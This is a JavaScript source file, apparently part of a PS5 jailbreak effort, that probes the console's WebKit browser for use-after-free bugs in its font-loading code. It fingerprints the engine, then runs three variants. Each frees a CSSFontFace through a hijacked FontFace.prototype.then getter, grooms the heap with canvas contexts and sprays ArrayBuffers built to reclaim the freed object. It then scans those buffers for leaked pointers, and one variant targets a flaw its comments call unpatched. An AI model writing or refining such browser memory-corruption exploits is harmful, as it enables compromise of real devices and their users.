/* 14.05 WebKit probe v2: real engine fingerprint + CSSFontFace UAF tests.
 *
 * Variant A: upstream regression trigger for WebKit bug 312202
 *   (FontFaceSet::load UAF; fix db05eacaeb0c, PS5 14.20+ patched).
 *   LayoutTests/fast/text/fontface-setstatus-crash.html recipe:
 *     CSS @font-face family x src local(Arial) unicode-range U+0042
 *     JS FontFace x local(Helvetica) unicode-range U+0041, void A.loaded()
 *     FontFace.prototype.then getter removes the rule + forces style recalc
 *     document.fonts.load('1em x', 'AB')
 *   CRITICAL: never iterate document.fonts before the trigger. Wrapping a
 *   CSS-connected face in a JS FontFace holds a strong Ref<CSSFontFace> and
 *   prevents the free (this is why v1 reported CLEAN).
 *   After free: spray 2000 x ArrayBuffer(192) filled like galberik
 *   (maxOp=512 at +100, status=Success(3) at +130, id at +168).
 *   If vulnerable, native continues with the dangling CSSFontFace:
 *   wrapper() writes WeakPtr m_wrapper (+104) and clients table (+88).
 *
 * Variant B: same trigger plus galberik 14.00/14.10 heap groom
 *   (1700 canvas 2D contexts with DASH line dash, 8 controls, 3 FontFaceSets,
 *    post-carrier 1700 strings + save/lineWidth=2) in case reclaim geometry
 *   needs the PS5 layout.
 *
 * Variant C: CSSFontFace iterateClients UAF (CVE-2026-43715, WK-1400,
 *   PS5 14.20 unpatched per Khal0da research, V974B recipe):
 *   CSS face via document.fonts.values(), eager FACE.loaded, FACE.load();
 *   getter does RULE.style.setProperty('font-weight','bold') + layout (adopt
 *   frees the old CSSFontFace), then zeroed 192B ArrayBuffer wave; after
 *   iterateClients returns m_status=Success(3) writeback at +130.
 *
 * Every variant flushes the relay before and after the trigger.
 */
(function () {
  "use strict";

  var CARRIER_SIZE = 192;
  var MAX_OP_OFFSET = 100;
  var STATUS_OFFSET = 130;
  var ID_OFFSET = 168;
  var TABLE_OFFSET = 88;
  var WRAPPER_OFFSET = 104;
  var OP_COUNT_OFFSET = 96;
  var GROOM_PAIRS = 1700;

  var BIT_BUFFER = new ArrayBuffer(8);
  var BIT_U32 = new Uint32Array(BIT_BUFFER);
  var BIT_F64 = new Float64Array(BIT_BUFFER);

  function float64_from_bits(lo, hi) {
    BIT_U32[0] = lo >>> 0;
    BIT_U32[1] = hi >>> 0;
    return BIT_F64[0];
  }
  function put32(v, off, x) {
    v[off] = x & 255;
    v[off + 1] = (x >>> 8) & 255;
    v[off + 2] = (x >>> 16) & 255;
    v[off + 3] = (x >>> 24) & 255;
  }
  function read32(v, off) {
    return (v[off] | (v[off + 1] << 8) | (v[off + 2] << 16) | (v[off + 3] << 24)) >>> 0;
  }
  function qword(v, off) {
    var x = 0n;
    for (var i = 7; i >= 0; i--) x = (x << 8n) | BigInt(v[off + i]);
    return x;
  }
  function hex64(x) {
    return "0x" + x.toString(16).padStart(16, "0");
  }
  function errStr(e) {
    if (!e) return "none";
    var n = e.name ? String(e.name) : "Error";
    var m = e.message ? String(e.message) : String(e);
    return (n + ":" + m).slice(0, 160);
  }
  function hasFn(obj, name) {
    try { return typeof obj[name] === "function"; } catch (e) { return false; }
  }
  function hasProp(obj, name) {
    try { return typeof obj[name] !== "undefined"; } catch (e) { return false; }
  }

  function feats() {
    var out = [];
    function add(k, v) { out.push(k + "=" + (v ? 1 : 0)); }
    function def(k, fn) { var v = false; try { v = !!fn(); } catch (e) { v = false; } add(k, v); }
    def("groupBy", function () { return typeof Object.groupBy === "function"; });
    def("mapGroupBy", function () { return typeof Map.groupBy === "function"; });
    def("withResolvers", function () { return hasFn(Promise, "withResolvers"); });
    def("promiseTry", function () { return typeof Promise.try === "function"; });
    def("fromAsync", function () { return hasFn(Array, "fromAsync"); });
    def("iteratorHelpers", function () { return typeof Iterator === "function" && !!Iterator.prototype && hasFn(Iterator.prototype, "map"); });
    def("setUnion", function () { return hasFn(Set.prototype, "union"); });
    def("setDiff", function () { return hasFn(Set.prototype, "difference"); });
    def("setInter", function () { return hasFn(Set.prototype, "intersection"); });
    def("setIsSub", function () { return hasFn(Set.prototype, "isSubsetOf"); });
    def("setSymDiff", function () { return hasFn(Set.prototype, "symmetricDifference"); });
    def("abTransfer", function () { return hasFn(ArrayBuffer.prototype, "transfer"); });
    def("abTransferToFixed", function () { return hasFn(ArrayBuffer.prototype, "transferToFixedLength"); });
    def("abResize", function () { return hasFn(ArrayBuffer.prototype, "resize"); });
    def("isWellFormed", function () { return hasFn(String.prototype, "isWellFormed"); });
    def("toWellFormed", function () { return hasFn(String.prototype, "toWellFormed"); });
    def("reEscaper", function () { return typeof RegExp.escape === "function"; });
    def("reVFlag", function () { new RegExp("", "v"); return true; });
    def("reDupNamed", function () { new RegExp("(?<a>x)|(?<a>y)"); return true; });
    def("urlParse", function () { return typeof URL.parse === "function"; });
    def("urlCanParse", function () { return hasFn(URL, "canParse"); });
    def("f16", function () { return typeof Float16Array === "function"; });
    def("sumPrecise", function () { return typeof Math.sumPrecise === "function"; });
    def("errIsError", function () { return typeof Error.isError === "function"; });
    def("fromBase64", function () { return hasFn(Uint8Array, "fromBase64"); });
    def("fromHex", function () { return hasFn(Uint8Array, "fromHex"); });
    def("durFmt", function () { return typeof Intl.DurationFormat === "function"; });
    def("temporal", function () { return typeof Temporal === "object" && Temporal !== null; });
    def("structClone", function () { return typeof structuredClone === "function"; });
    def("weakRef", function () { return typeof WeakRef === "function"; });
    def("finReg", function () { return typeof FinalizationRegistry === "function"; });
    def("bigint", function () { return typeof BigInt === "function"; });
    def("sab", function () { return typeof SharedArrayBuffer === "function"; });
    def("wasm", function () { return typeof WebAssembly === "object" && WebAssembly !== null; });
    def("wasmStreaming", function () { return typeof WebAssembly === "object" && hasFn(WebAssembly, "instantiateStreaming"); });
    def("wasmMemory64", function () { return typeof WebAssembly === "object" && !!WebAssembly.Memory && /64/.test(String(WebAssembly.Memory)); });
    def("offscreen", function () { return typeof OffscreenCanvas === "function"; });
    def("webgl2", function () { var c = document.createElement("canvas"); return !!c.getContext("webgl2"); });
    def("webgl1", function () { var c = document.createElement("canvas"); return !!c.getContext("webgl"); });
    def("webgpu", function () { return !!(navigator.gpu); });
    def("audio", function () { return typeof AudioContext === "function" || typeof webkitAudioContext === "function"; });
    def("idb", function () { return typeof indexedDB !== "undefined"; });
    def("sw", function () { return !!(navigator.serviceWorker); });
    def("worker", function () { return typeof Worker === "function"; });
    def("msgch", function () { return typeof MessageChannel === "function"; });
    def("uuid", function () { return !!(crypto && hasFn(crypto, "randomUUID")); });
    def("segmenter", function () { return typeof Intl.Segmenter === "function"; });
    def("toSorted", function () { return hasFn(Array.prototype, "toSorted"); });
    def("toReversed", function () { return hasFn(Array.prototype, "toReversed"); });
    def("findLast", function () { return hasFn(Array.prototype, "findLast"); });
    def("objHasOwn", function () { return hasFn(Object, "hasOwn"); });
    def("arrayAt", function () { return hasFn(Array.prototype, "at"); });
    def("fontFace", function () { return typeof FontFace === "function"; });
    def("fontFaceSet", function () { return typeof FontFaceSet === "function"; });
    def("fontsLoad", function () { return !!(document.fonts && hasFn(document.fonts, "load")); });
    def("fontsCheck", function () { return !!(document.fonts && hasFn(document.fonts, "check")); });
    def("fontsValues", function () { return !!(document.fonts && hasFn(document.fonts, "values")); });
    def("sendBeacon", function () { return hasFn(navigator, "sendBeacon"); });
    def("fetch", function () { return typeof fetch === "function"; });
    def("resObs", function () { return typeof ResizeObserver === "function"; });
    def("abortAny", function () { return hasFn(AbortSignal, "any"); });
    def("abortTimeout", function () { return hasFn(AbortSignal, "timeout"); });
    def("streams", function () { return typeof ReadableStream === "function"; });
    def("compression", function () { return typeof CompressionStream === "function"; });
    def("dialog", function () { return typeof HTMLDialogElement === "function"; });
    def("popover", function () { return typeof HTMLElement !== "undefined" && hasFn(HTMLElement.prototype, "showPopover"); });
    def("viewTrans", function () { return !!document.startViewTransition; });
    def("cssHas", function () { return !!(window.CSS && hasFn(CSS, "supports") && CSS.supports("selector(:has(*))")); });
    def("cssNesting", function () { return !!(window.CSS && hasFn(CSS, "supports") && CSS.supports("& div { color: red; }")); });
    return out.join(" ");
  }

  function runProbe(mark) {
    function log(tag, detail) {
      try { mark(tag, detail == null ? "" : String(detail)); } catch (e) {}
    }
    function flush() {
      try { if (window.PHLog && window.PHLog.flushRelay) window.PHLog.flushRelay(); } catch (e) {}
    }

    window.__fontProbeKeep = window.__fontProbeKeep || [];

    // ---- Fingerprint (all checks real) ----
    var ua = "";
    try { ua = navigator.userAgent || "unknown"; } catch (e) {}
    log("FP-UA", ua + " | app=" + (navigator.appVersion || "?") + " | plat=" + (navigator.platform || "?"));
    log("FP-FEAT", feats());
    try {
      var ffp = [], fsp = [];
      for (var pk in FontFace.prototype) ffp.push(pk);
      for (var pk2 in FontFaceSet.prototype) fsp.push(pk2);
      log("FP-PROTO", "FF=" + ffp.join(",") + " | FFS=" + fsp.join(","));
    } catch (eProto) {
      log("FP-PROTO", "ERR " + errStr(eProto));
    }
    flush();

    if (typeof FontFace === "undefined" || !document.fonts || typeof document.fonts.load !== "function") {
      log("FONT2-ENV", "missing FontFace/document.fonts.load");
      flush();
      return Promise.resolve(false);
    }

    function makeCarrier(id, prefill) {
      var ab = new ArrayBuffer(CARRIER_SIZE);
      var v = new Uint8Array(ab);
      if (prefill) {
        put32(v, MAX_OP_OFFSET, 512);
        v[STATUS_OFFSET] = 3;
      }
      put32(v, ID_OFFSET, id >>> 0);
      return v;
    }

    /* Generic trigger runner for variants A/B (FontFaceSet::load UAF). */
    function runLoadVariant(tag, opts) {
      return new Promise(function (resolveVariant) {
        var finished = false;
        var carriers = [];
        var carrierIds = [];
        var contexts = [];
        var controls = [];
        var fontSets = [];
        var postStrings = [];
        var styleEl = null;
        var A = null;
        var firedCount = 0;
        var jobCount = 0;
        var firedThis = [];
        var mutated = false;
        var timers = [];
        var t0 = Date.now();

        function clearTimers() {
          for (var i = 0; i < timers.length; i++) { try { clearTimeout(timers[i]); } catch (e) {} }
        }

        function scanNow(phase, quietClean) {
          if (mutated) return true;
          var modified = 0, tableNZ = 0, wrapNZ = 0, stChg = 0, opBad = 0;
          var details = [];
          for (var i = 0; i < carriers.length; i++) {
            var v = carriers[i], id = carrierIds[i];
            var changed = 0, diffs = [];
            for (var o = 0; o < CARRIER_SIZE; o++) {
              var exp = 0;
              if (o === MAX_OP_OFFSET) exp = 0x00;
              else if (o === MAX_OP_OFFSET + 1) exp = 0x02;
              else if (o === STATUS_OFFSET) exp = 3;
              else if (o >= ID_OFFSET && o <= ID_OFFSET + 3) exp = (id >>> (8 * (o - ID_OFFSET))) & 255;
              if (v[o] !== exp) {
                changed++;
                if (diffs.length < 16) diffs.push(o + ":" + v[o].toString(16));
              }
            }
            var t = qword(v, TABLE_OFFSET), w = qword(v, WRAPPER_OFFSET);
            if (t !== 0n) tableNZ++;
            if (w !== 0n) wrapNZ++;
            if (v[STATUS_OFFSET] !== 3) stChg++;
            if (read32(v, MAX_OP_OFFSET) !== 512) opBad++;
            if (changed) {
              modified++;
              if (details.length < 8) details.push("i" + i + "[" + diffs.join(",") + "] t=" + hex64(t) + " w=" + hex64(w) + " st=" + v[STATUS_OFFSET]);
            }
          }
          if (modified > 0) {
            mutated = true;
            log("FONT2-SCAN-MUTATION", "v=" + tag + " phase=" + phase + " carriers=" + carriers.length +
              " modified=" + modified + " tableNZ=" + tableNZ + " wrapNZ=" + wrapNZ +
              " stChg=" + stChg + " opBad=" + opBad + " fired=" + firedCount + " job=" + jobCount +
              " ms=" + (Date.now() - t0) + " | " + details.join(" ; "));
            flush();
            return true;
          }
          if (!quietClean) {
            log("FONT2-SCAN-CLEAN", "v=" + tag + " phase=" + phase + " carriers=" + carriers.length +
              " modified=0 fired=" + firedCount + " job=" + jobCount +
              " tableNZ=0 wrapNZ=0 stChg=0 opBad=0 ms=" + (Date.now() - t0));
            flush();
          }
          return false;
        }

        function finish(phase) {
          if (finished) return;
          finished = true;
          clearTimers();
          scanNow(phase, false);
          try { delete FontFace.prototype.then; } catch (e1) {}
          if (!mutated && A) {
            try { document.fonts.delete(A); } catch (e2) {}
          }
          window.__fontProbeKeep.push({ tag: tag, carriers: carriers, contexts: contexts, controls: controls, fontSets: fontSets, postStrings: postStrings, style: styleEl, face: A });
          resolveVariant(mutated);
        }

        // ---- pre-groom (variant B) ----
        if (opts.groom) {
          try {
            var nonce = (((Date.now() >>> 0) & 0x7ff) << 1) >>> 0;
            var b0 = (0x00100000 + nonce) >>> 0;
            var DASH = [
              float64_from_bits(0, b0), float64_from_bits(0, 0x00400000), 0, 0,
              float64_from_bits(0, b0), float64_from_bits(0, 0x00400000), 0, 0, 0, 0
            ];
            var okCtx = 0;
            for (var pg = 0; pg < GROOM_PAIRS; pg++) {
              var canvas = document.createElement("canvas");
              canvas.width = 0;
              canvas.height = 0;
              var context = canvas.getContext("2d");
              if (!context) break;
              if (context.getLineDash().length !== 0 || context.lineWidth !== 1) break;
              context.save();
              context.lineWidth = 2;
              context.restore();
              if (context.lineWidth !== 1 || context.getLineDash().length !== 0) break;
              context.setLineDash(DASH);
              contexts.push(context);
              okCtx++;
            }
            for (var ctl = 0; ctl < 8; ctl++) {
              var ctrl = new Uint8Array(new ArrayBuffer(CARRIER_SIZE));
              put32(ctrl, MAX_OP_OFFSET, 512);
              ctrl[STATUS_OFFSET] = 3;
              controls.push(ctrl);
            }
            for (var fs = 0; fs < 3; fs++) { try { fontSets.push(new FontFaceSet([])); } catch (eFs) {} }
            log("FONT2-GROOM", "v=" + tag + " ctx=" + okCtx + " controls=" + controls.length + " sets=" + fontSets.length);
            flush();
          } catch (eG) {
            log("FONT2-GROOM-ERR", "v=" + tag + " " + errStr(eG));
            flush();
          }
        }

        // ---- setup: CSS face first, then JS face A, then eager A.loaded ----
        var fam = "fz" + Math.random().toString(36).slice(2, 7) + tag;
        try {
          styleEl = document.createElement("style");
          styleEl.id = "fp2style_" + tag;
          styleEl.textContent = "@font-face{font-family:" + fam + ";src:local(Arial);unicode-range:U+0042;}";
          document.head.appendChild(styleEl);
          void document.body.offsetHeight;
          A = new FontFace(fam, "local(Helvetica)", { unicodeRange: "U+0041" });
          document.fonts.add(A);
          void A.loaded;
          log("FONT2-SETUP", "v=" + tag + " fam=" + fam + " groom=" + (opts.groom ? 1 : 0) + " remove=" + opts.removeMode + " carriers=" + opts.carriers);
          flush();
        } catch (eSetup) {
          log("FONT2-SETUP-ERR", "v=" + tag + " " + errStr(eSetup));
          flush();
          resolveVariant(false);
          return;
        }

        // ---- install then getter ----
        try {
          Object.defineProperty(FontFace.prototype, "then", {
            configurable: true,
            get: function () {
              firedCount++;
              var self = this;
              var info = "?";
              try {
                var famT = "?";
                try { famT = String(self.family); } catch (eF) {}
                var stT = "?";
                try { stT = String(self.status); } catch (eS) {}
                info = famT + "/" + stT;
                if (firedThis.length < 6) firedThis.push(info);
              } catch (eI) {}
              if (firedCount === 1) {
                try {
                  if (opts.removeMode === "deleteRule") {
                    var sheet = styleEl.sheet;
                    if (sheet && sheet.cssRules && sheet.cssRules.length) sheet.deleteRule(0);
                  } else if (opts.removeMode === "removeChild") {
                    if (styleEl.parentNode) styleEl.parentNode.removeChild(styleEl);
                  } else {
                    try { var sh2 = styleEl.sheet; if (sh2 && sh2.cssRules && sh2.cssRules.length) sh2.deleteRule(0); } catch (eD) {}
                    if (styleEl.parentNode) styleEl.parentNode.removeChild(styleEl);
                  }
                } catch (eRm) {
                  log("FONT2-REMOVE-ERR", "v=" + tag + " " + errStr(eRm));
                }
                try {
                  void document.body.offsetTop;
                  void document.body.offsetHeight;
                  void document.documentElement.offsetHeight;
                  void document.documentElement.clientHeight;
                } catch (eL) {}
                try {
                  for (var i = 0; i < opts.carriers; i++) {
                    var id = (0x63000000 + i) >>> 0;
                    carriers.push(makeCarrier(id, true));
                    carrierIds.push(id);
                  }
                } catch (eSp) {
                  log("FONT2-SPRAY-ERR", "v=" + tag + " " + errStr(eSp));
                }
                if (opts.postGroom && contexts.length) {
                  try {
                    for (var t = 0; t < contexts.length; t++) {
                      var chars = new Array(60);
                      for (var c = 0; c < 60; c++) {
                        var m = c % 32;
                        var v0 = (m === 4 || m === 13) ? 1 : 0;
                        if (c === 55) v0 = t & 255;
                        if (c === 56) v0 = 2;
                        chars[c] = String.fromCharCode(v0);
                      }
                      postStrings.push(String.fromCharCode.apply(null, chars));
                      contexts[t].save();
                      contexts[t].lineWidth = 2;
                    }
                  } catch (ePG) {
                    log("FONT2-POSTGROOM-ERR", "v=" + tag + " " + errStr(ePG));
                  }
                }
                var rulesLeft = -1;
                try { if (styleEl && styleEl.sheet) rulesLeft = styleEl.sheet.cssRules.length; } catch (eRL) {}
                log("FONT2-GETTER", "v=" + tag + " fire=1 this=" + info + " carriers=" + carriers.length +
                  " rulesLeft=" + rulesLeft + " styleDetached=" + (!styleEl.parentNode ? 1 : 0) + " ms=" + (Date.now() - t0));
                flush();
                return function (res, rej) {
                  jobCount++;
                  scanNow("job", false);
                  try { if (typeof res === "function") res(self); } catch (eR) {}
                };
              }
              if (firedCount <= 6) log("FONT2-GETTER-EXTRA", "v=" + tag + " fire=" + firedCount + " this=" + info);
              return undefined;
            },
            set: function () {}
          });
        } catch (eDef) {
          log("FONT2-DEFINE-ERR", "v=" + tag + " " + errStr(eDef));
          flush();
          resolveVariant(false);
          return;
        }

        // ---- trigger ----
        var p = null;
        try {
          p = document.fonts.load("1em " + fam, "AB");
          log("FONT2-LOAD-CALLED", "v=" + tag + " firedAfterCall=" + firedCount + " job=" + jobCount + " promise=" + (p && typeof p.then));
          flush();
        } catch (eLoad) {
          log("FONT2-LOAD-THREW", "v=" + tag + " " + errStr(eLoad));
          flush();
        }
        if (p && typeof p.then === "function") {
          try {
            p.then(
              function (faces) {
                log("FONT2-LOAD-RESOLVED", "v=" + tag + " faces=" + (faces ? faces.length : "null") + " fired=" + firedCount + " job=" + jobCount);
                finish("resolve");
              },
              function (err) {
                log("FONT2-LOAD-REJECTED", "v=" + tag + " err=" + errStr(err) + " fired=" + firedCount + " job=" + jobCount);
                finish("reject");
              }
            );
          } catch (eThen) {
            log("FONT2-PROMISE-ERR", "v=" + tag + " " + errStr(eThen));
          }
        }
        timers.push(setTimeout(function () { scanNow("t200", true); }, 200));
        timers.push(setTimeout(function () { scanNow("t700", true); }, 700));
        timers.push(setTimeout(function () {
          if (!finished) {
            log("FONT2-TIMEOUT", "v=" + tag + " fired=" + firedCount + " job=" + jobCount + " firedThis=" + firedThis.join("|"));
            finish("final");
          }
        }, 1800));
      });
    }

    /* Variant C: CSSFontFace iterateClients UAF (CVE-2026-43715, Khal0da V974B). */
    function runIterateVariant(tag) {
      return new Promise(function (resolveVariant) {
        var finished = false;
        var carriers = [];
        var carrierIds = [];
        var styleEl = null;
        var FACE = null;
        var RULE = null;
        var fired = 0;
        var mutated = false;
        var timers = [];
        var t0 = Date.now();

        function clearTimers() { for (var i = 0; i < timers.length; i++) { try { clearTimeout(timers[i]); } catch (e) {} } }

        function scanNow(phase, quietClean) {
          if (mutated) return true;
          var modified = 0, st3 = 0, ptr88 = 0, ptr104 = 0;
          var details = [];
          for (var i = 0; i < carriers.length; i++) {
            var v = carriers[i], id = carrierIds[i];
            var changed = 0, diffs = [];
            for (var o = 0; o < CARRIER_SIZE; o++) {
              var exp = 0;
              if (o >= ID_OFFSET && o <= ID_OFFSET + 3) exp = (id >>> (8 * (o - ID_OFFSET))) & 255;
              if (v[o] !== exp) {
                changed++;
                if (diffs.length < 16) diffs.push(o + ":" + v[o].toString(16));
              }
            }
            var t = qword(v, TABLE_OFFSET), w = qword(v, WRAPPER_OFFSET);
            if (t !== 0n) ptr88++;
            if (w !== 0n) ptr104++;
            if (v[STATUS_OFFSET] !== 0) st3++;
            if (changed) {
              modified++;
              if (details.length < 8) details.push("i" + i + "[" + diffs.join(",") + "] t=" + hex64(t) + " w=" + hex64(w) + " st=" + v[STATUS_OFFSET]);
            }
          }
          if (modified > 0) {
            mutated = true;
            log("FONT2-ITER-MUTATION", "v=" + tag + " phase=" + phase + " carriers=" + carriers.length +
              " modified=" + modified + " stNZ=" + st3 + " ptr88=" + ptr88 + " ptr104=" + ptr104 +
              " fired=" + fired + " ms=" + (Date.now() - t0) + " | " + details.join(" ; "));
            flush();
            return true;
          }
          if (!quietClean) {
            log("FONT2-ITER-CLEAN", "v=" + tag + " phase=" + phase + " carriers=" + carriers.length +
              " modified=0 fired=" + fired + " stNZ=0 ptr88=0 ptr104=0 ms=" + (Date.now() - t0));
            flush();
          }
          return false;
        }

        function finish(phase) {
          if (finished) return;
          finished = true;
          clearTimers();
          scanNow(phase, false);
          try { delete FontFace.prototype.then; } catch (e1) {}
          if (!mutated) {
            try { if (styleEl && styleEl.parentNode) styleEl.parentNode.removeChild(styleEl); } catch (e2) {}
            try { if (FACE) document.fonts.delete(FACE); } catch (e3) {}
          }
          window.__fontProbeKeep.push({ tag: tag, carriers: carriers, style: styleEl, face: FACE });
          resolveVariant(mutated);
        }

        try {
          var fam = "it" + Math.random().toString(36).slice(2, 7) + tag;
          styleEl = document.createElement("style");
          styleEl.id = "fpitstyle_" + tag;
          styleEl.textContent = "@font-face { font-family: '" + fam + "'; src: local('Arial'); }";
          document.head.appendChild(styleEl);
          document.body.offsetHeight;
          RULE = styleEl.sheet.cssRules[0];
          var it = document.fonts.values(), e;
          while (!(e = it.next()).done) {
            if (String(e.value.family).replace(/['"]/g, "") === fam) { FACE = e.value; break; }
          }
          if (!FACE) {
            log("FONT2-ITER-SETUP-ERR", "v=" + tag + " no CSS face");
            flush();
            resolveVariant(false);
            return;
          }
          log("FONT2-ITER-SETUP", "v=" + tag + " fam=" + fam + " status=" + FACE.status);
          flush();
        } catch (eSetup) {
          log("FONT2-ITER-SETUP-ERR", "v=" + tag + " " + errStr(eSetup));
          flush();
          resolveVariant(false);
          return;
        }

        try {
          Object.defineProperty(FontFace.prototype, "then", {
            configurable: true,
            get: function () {
              fired++;
              if (fired === 1) {
                log("FONT2-ITER-GETTER", "v=" + tag + " fire=1 status=" + (FACE ? FACE.status : "?") + " ms=" + (Date.now() - t0));
                try {
                  RULE.style.setProperty("font-weight", "bold");
                  document.body.offsetHeight;
                } catch (eAd) {
                  log("FONT2-ITER-ADOPT-ERR", "v=" + tag + " " + errStr(eAd));
                }
                try {
                  for (var i = 0; i < 600; i++) {
                    var id = (0x64000000 + i) >>> 0;
                    var v = makeCarrier(id, false); // zeroed + id marker
                    carriers.push(v);
                    carrierIds.push(id);
                  }
                } catch (eSp) {
                  log("FONT2-ITER-SPRAY-ERR", "v=" + tag + " " + errStr(eSp));
                }
                log("FONT2-ITER-FREE", "v=" + tag + " carriers=" + carriers.length + " ms=" + (Date.now() - t0));
                flush();
              }
              return undefined;
            },
            set: function () {}
          });
        } catch (eDef) {
          log("FONT2-ITER-DEFINE-ERR", "v=" + tag + " " + errStr(eDef));
          flush();
          resolveVariant(false);
          return;
        }

        var p = null;
        try {
          var eager = FACE.loaded;
          log("FONT2-ITER-EAGER", "v=" + tag + " type=" + (eager && eager.constructor ? eager.constructor.name : typeof eager));
          p = FACE.load();
          log("FONT2-ITER-LOAD", "v=" + tag + " firedAfterCall=" + fired + " promise=" + (p && typeof p.then));
          flush();
        } catch (eLoad) {
          log("FONT2-ITER-LOAD-ERR", "v=" + tag + " " + errStr(eLoad));
          flush();
        }
        function after(phase) {
          log("FONT2-ITER-AFTER", "v=" + tag + " phase=" + phase + " fired=" + fired + " ms=" + (Date.now() - t0));
          scanNow(phase, false);
          if (!mutated) {
            timers.push(setTimeout(function () { if (!finished) finish("t300"); }, 300));
          } else {
            finish(phase);
          }
        }
        if (p && typeof p.then === "function") {
          try { p.then(function () { after("resolve"); }, function (err) { log("FONT2-ITER-REJECT", "v=" + tag + " " + errStr(err)); after("reject"); }); }
          catch (eT) { log("FONT2-ITER-THEN-ERR", "v=" + tag + " " + errStr(eT)); }
        } else {
          log("FONT2-ITER-NOPROMISE", "v=" + tag);
          timers.push(setTimeout(function () { after("nopromise"); }, 100));
        }
        timers.push(setTimeout(function () { scanNow("t120", true); }, 120));
        timers.push(setTimeout(function () {
          if (!finished) { log("FONT2-ITER-TIMEOUT", "v=" + tag + " fired=" + fired); finish("final"); }
        }, 1500));
      });
    }

    // ---- run variants in order, stop on first mutation ----
    return (async function () {
      var a = await runLoadVariant("A", { groom: false, postGroom: false, removeMode: "deleteRule", carriers: 2000 });
      if (a) return true;
      var b = await runLoadVariant("B", { groom: true, postGroom: true, removeMode: "removeChild", carriers: 2000 });
      if (b) return true;
      var c = await runIterateVariant("C");
      return c;
    })();
  }

  window.__runFontProbe = runProbe;
})();
